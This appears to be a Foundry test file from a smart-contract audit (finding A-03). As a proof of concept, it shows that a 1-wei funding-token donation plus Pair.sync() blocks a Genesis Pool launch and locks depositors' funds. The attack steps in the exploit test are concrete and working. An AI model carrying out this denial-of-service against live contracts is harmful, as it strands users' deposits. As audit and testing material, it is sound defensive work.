// SPDX-License-Identifier: MIT
pragma solidity 0.8.13;

import "forge-std/Test.sol";
import {PairFactory} from "contracts/factories/PairFactory.sol";
import {PairGenerator} from "contracts/PairGenerator.sol";
import {Pair} from "contracts/Pair.sol";
import {RouterV2} from "contracts/RouterV2.sol";
import {GenesisPool} from "contracts/GenesisPool.sol";
import {FixedAuction} from "contracts/FixedAuction.sol";
import {CustomToken} from "contracts/CustomToken.sol";
import {IGenesisPoolBase} from "contracts/interfaces/IGenesisPoolBase.sol";

contract MockGaugeA3 {
    function depositsForGenesis(address, uint256, uint256 amt) external {
        (bool ok,) = msg.sender.call(abi.encodeWithSignature("liquidityPoolInfo()"));
        ok;
        // pull LP like GaugeV2._depositsForGenesis
        address pair = GenesisPool(msg.sender).getLiquidityPoolInfo().pairAddress;
        require(Pair(pair).transferFrom(msg.sender, address(this), amt));
    }
}

/// A-03: anyone can brick a Genesis Pool launch with a 1-wei funding-token donation + Pair.sync().
/// The test contract plays GenesisPoolManager (same call sequence: approvePool, depositToken,
/// transferIncentives, setPoolStatus, setGenesisStatus(false), launch).
contract A03_GenesisLaunchDoS is Test, IGenesisPoolBase {
    PairFactory factory;
    RouterV2 router;
    GenesisPool gp;
    CustomToken nativeT;
    CustomToken fundingT;
    address pair;
    MockGaugeA3 gauge;
    address tokenOwner = address(0x0A7E);
    address depositor = address(0xD3F0);
    address attacker = address(0xBAD);

    function setUp() public {
        vm.warp(1_000_000 * 1800);
        PairGenerator gen = new PairGenerator();
        factory = new PairFactory();
        factory.initialize(address(gen));
        factory.setGenesisManager(address(this));
        router = new RouterV2(address(factory), address(0xEEEE), address(0), address(0), address(0), address(0));

        nativeT = new CustomToken("NAT", "NAT", 0);
        fundingT = new CustomToken("FUND", "FUND", 0);
        fundingT.mint(depositor, 1000e18);
        fundingT.mint(attacker, 1); // 1 wei

        FixedAuction auction = new FixedAuction();
        auction.initialize();
        gp = new GenesisPool(address(this), address(0x1234), tokenOwner, address(nativeT), address(fundingT));
        nativeT.mint(address(gp), 1000e18); // GenesisPoolManager.depositNativeToken moves the native tokens in

        GenesisInfo memory gi = GenesisInfo({
            tokenOwner: tokenOwner, nativeToken: address(nativeT), fundingToken: address(fundingT), stable: false,
            duration: 2 * 1800, threshold: 5000, supplyPercent: 10000, startPrice: 1e18, startTime: block.timestamp, maturityTime: 0
        });
        TokenAllocation memory ta = TokenAllocation(1000e18, 1000e18, 0, 0, 0);
        gp.setGenesisPoolInfo(gi, ta, address(auction));

        // approveGenesisPool: pair created empty and flagged genesis
        pair = factory.createPair(address(nativeT), address(fundingT), false);
        factory.setGenesisStatus(pair, true);
        gp.approvePool(pair);

        // a depositor funds the pool fully
        vm.prank(depositor);
        fundingT.approve(address(gp), type(uint256).max);
        gp.depositToken(depositor, 1000e18);

        gauge = new MockGaugeA3();
        gp.transferIncentives(address(gauge), address(0x1), address(0x2)); // PRE_LAUNCH
        gp.setPoolStatus(PoolStatus.PRE_LAUNCH_DEPOSIT_DISABLED);           // checkBeforeEpochFlip
    }

    function _launch() internal {
        // GenesisPoolManager._launchPool
        factory.setGenesisStatus(pair, false);
        gp.launch(address(router), 2 days);
    }

    function test_A03_control_launchWorks() public {
        _launch();
        assertEq(uint8(gp.poolStatus()), uint8(PoolStatus.LAUNCH));
        assertGt(Pair(pair).balanceOf(address(gauge)), 0);
    }

    function test_A03_oneWeiDonationAndSyncBricksLaunch() public {
        // attacker: 1 wei of funding token into the empty genesis pair, then sync()
        vm.startPrank(attacker);
        fundingT.transfer(pair, 1);
        Pair(pair).sync();
        vm.stopPrank();
        assertEq(Pair(pair).reserve0() + Pair(pair).reserve1(), 1);

        // the launch (called inside GenesisPoolManager.checkAtEpochFlip / EpochController.performUpkeep) reverts
        factory.setGenesisStatus(pair, false);
        vm.expectRevert(bytes("INL"));
        gp.launch(address(router), 2 days);

        // the pool is stuck in PRE_LAUNCH_DEPOSIT_DISABLED: depositors cannot claim back, native cannot be claimed
        assertEq(uint8(gp.poolStatus()), uint8(PoolStatus.PRE_LAUNCH_DEPOSIT_DISABLED));
        vm.prank(depositor);
        vm.expectRevert(bytes("INS"));
        gp.claimDeposits();
        assertEq(fundingT.balanceOf(address(gp)), 1000e18, "funds locked in the genesis pool");
    }
}
